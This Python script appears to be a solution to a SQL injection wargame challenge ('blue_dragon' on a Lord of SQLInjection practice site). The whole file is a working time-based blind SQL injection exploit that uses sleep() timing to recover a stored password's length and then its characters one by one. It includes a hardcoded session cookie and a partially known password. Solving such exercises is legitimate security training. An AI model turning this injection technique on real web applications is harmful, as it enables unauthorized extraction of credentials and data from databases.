import requests
import string
import time

url = "https://los.rubiya.kr/chall/blue_dragon_23f2e3c81dca66e496c7de2d63b82984.php"

def req(id, pw='a'):
    res = requests.get(url, params={
        'id': id,
        'pw': pw
    }, cookies={'PHPSESSID': '0p2p6jhvum0qn6lsk0gfek33qa'})
    return res.text

def leak(payload):
    start = time.time()
    req(f"' or (select @a:=pw) union select {payload} or sleep(3) #")
    end =  time.time()
    
    return (end - start) < 3
 
length = 1

while True:
    print("Trying:", length)

    if leak(f"length(@a)={length}"):
        print("Length:", length)
        break

    length +=1

charset = string.digits + string.ascii_lowercase
password = 'd948b8a0'

while len(password) < length:
    for char in charset:
        print("Trying:", char, '|', password)

        if leak(f"@a like '{password}{char}%'"):
            password += char
            break

print("Password:", password)

if "clear" in req('a', password).lower():
    print("> Success")